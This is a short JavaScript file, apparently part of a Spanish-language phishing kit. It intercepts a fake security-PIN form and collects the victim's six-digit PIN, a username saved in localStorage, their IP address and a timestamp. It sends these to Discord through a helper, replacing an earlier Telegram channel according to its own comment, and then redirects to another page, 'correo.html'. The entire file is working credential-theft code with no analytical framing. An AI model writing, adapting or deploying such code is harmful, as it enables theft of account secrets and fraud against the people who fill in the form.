document.addEventListener('DOMContentLoaded', () => {
    const pinForm = document.getElementById('pinForm');
    const pinInput = document.querySelector('input[name="num_pin"]');
    const pinButton = document.querySelector('.btn');

    const REDIRECCION_URL = 'correo.html';

    pinForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const pin = pinInput.value;
        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        const ipUsuario = await obtenerIP();
        const fechaHora = obtenerFechaHora();

        const mensaje = `🔐 Nuevo PIN de Seguridad Recibido\n\n` +
                        `👤 Usuario Asociado: ${usuario}\n` +
                        `🔢 PIN de 6 Dígitos: ${pin}\n` +
                        `🌐 Dirección IP: ${ipUsuario}\n` +
                        `⏰ Fecha y Hora: ${fechaHora}\n`;

        pinButton.disabled = true;
        pinButton.innerText = 'Validando...';

        // Aquí cambiamos Telegram por Discord
        await enviarADiscord(mensaje);

        window.location.href = REDIRECCION_URL;
    });
});
